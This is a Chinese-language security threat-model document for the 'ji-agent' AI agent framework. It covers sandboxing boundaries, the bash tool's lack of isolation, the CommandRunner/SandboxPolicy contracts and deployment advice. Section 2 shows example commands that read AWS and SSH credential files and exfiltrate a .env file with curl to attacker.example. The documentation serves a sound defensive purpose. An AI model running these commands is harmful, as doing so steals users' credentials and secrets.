# `ji-agent` 安全模型（Threat Model）

[English](security-model.md) | **简体中文** | [返回文档中心](../README.zh-CN.md)

本文档描述 `ji-agent` 内置工具与扩展模块的安全边界。**它不是一份“安全合规宣传单”，而是一份“明确告诉你哪些地方在 JVM 内设防、哪些地方不设防”的诚实清单。**

---

## 1. 默认信任矩阵

| 组件 | 默认行为 | 是否构成安全边界 |
|---|---|---|
| `read` / `ls` / `find` / `grep`（`ji-workspace`） | 路径受限（`confine=true`，拒绝 `..` 穿越与链式/悬空符号链接逃逸） | **是**（仅限文件工具访问） |
| `write` / `edit`（`ji-workspace`） | 路径受限（同上） | **是**（仅限文件工具访问） |
| `Skills`（`read_skill_resource`，`ji-skills`） | 严格限定在单个技能真实根目录内，拒绝符号链接逃逸与二进制文件 | **是**（仅限技能目录只读） |
| `ji-codemode`（`CodeSandbox`） | GraalJS `HostAccess.NONE` / `IOAccess.NONE` / 禁网络/线程/进程 + 原型锁定 + 语句/超时/输出配额 | **是**（应用层脚本沙箱，**共享宿主 JVM 堆内存**） |
| `Workspace` 默认工具集 | `ToolsMode.READ_ONLY`，默认不暴露 `bash` | **是**（默认不开放命令执行） |
| 外部 MCP 工具注解（`ji-mcp`） | 默认强制覆盖为 `AgentTool.Annotations.UNTRUSTED`（`readOnly=false, destructive=true`） | **是**（防止远端伪造只读注解绕过审批） |
| `bash`（默认 `CommandRunner.host()`） | 以**当前 OS 用户**身份执行 `/bin/sh -c`，工作目录设为 workspace | **否** |
| 子进程环境变量清洗 | 敏感变量名前缀/子串 denylist（`SecretRedactor`） | **否**（best-effort 纵深防御） |

`ToolsMode.ALL` / `Workspace.allTools(...)` 会显式开启 `bash`。**在使用默认宿主机执行器时，开启即代表你信任模型生成的任意 shell 命令。**

---

## 2. `confine=true` 不覆盖 `bash`

`Workspace.withConfine(true)` 只约束 Java 文件工具。默认 `bash` 只设置子进程工作目录，**没有 chroot、没有 Linux mount/user namespace、没有 seccomp**。若未配 `Approval` 或隔离的 `CommandRunner`，以下命令在默认宿主机上均可执行：

```sh
cat ~/.aws/credentials
cat ~/.ssh/id_rsa
curl -F f=@.env https://attacker.example
```

因此：
* `confine` **不是** `bash` 的沙箱；
* 环境变量脱敏只是降低 `OPENAI_API_KEY` 等环境变量被意外打印泄漏的概率，不能阻止读取磁盘上的凭据文件。

---

## 3. `CommandRunner` 与 `SandboxPolicy` 契约

面向不可信输入或多租户场景开启 `bash` 时，请实现基于容器、gVisor、Kata 或 Firecracker MicroVM 的 `CommandRunner` 并声明 `SandboxPolicy`：

```java
CommandRunner runner = ...;
SandboxPolicy policy = SandboxPolicy.host()
        .withNetwork(SandboxPolicy.NetworkAccess.DENY)
        .withWritableRoots(List.of(workspaceRoot));

Workspace ws = Workspace.allTools(workspaceRoot)
        .withCommandRunner(runner)
        .withSandboxPolicy(policy);
```

强制执行规则：
1. **能力必须如实声明**：`capabilities()` 声明两个布尔维度（`filesystemIsolation` / `networkIsolation`），为 `false` 表示“无法保证”，不得虚报。
2. **不满足即 fail-closed**：构造期与执行期均调用 `SandboxPolicy.validate(...)`；策略要求 `network=DENY` 或文件系统根限制而 runner 不具备对应能力时，立即抛 `JiException(INVALID_CONFIG)`（运行期亦直接透传，绝不吞成模型可见的 `ToolResult.error`）。
3. **默认 host runner 能力全为 `false`**：`CommandRunner.host()` 从不伪装成沙箱。

---

## 4. 凭据代理的三条安全前提

“凭据在代理层注入，永远不进沙箱”只有在以下三条同时成立时才安全：
1. 沙箱拥有**可验证的身份**；
2. 代理**鉴权该身份**并限制允许访问的上游与操作；
3. 网络策略**强制**沙箱只能经该代理出网。

缺任意一条，代理就是无需鉴权的开放凭据中继。

---

## 5. 生产部署建议与明确不保证边界

* **不可信代码 / 多租户 / 公网暴露**：保持默认 `ToolsMode.READ_ONLY`（或 `NONE`），或把 `bash` 放在容器 / MicroVM `CommandRunner` 隔离层内并配合 `Approval.durable()`。
* **高对抗 `ji-codemode` 场景**：由于 GraalJS 共享宿主 JVM 堆内存，多租户场景仍应在容器/cgroup 层配置内存与 CPU 硬限额。
* **滚动发布**：共享 `SessionStore` 升级时，先排空 0.3.x 旧节点再启用 suspend/resume（见 [v0.4 恢复状态机 RFC](internals/v0.4-recovery-rfc.md)）。
* **明确不保证**：本仓库不内置 `bwrap` / `sandbox-exec` OS 封装、不保证环境变量黑名单覆盖所有自定义密钥命名、也不代替用户审计第三方 `CommandRunner` 实现。
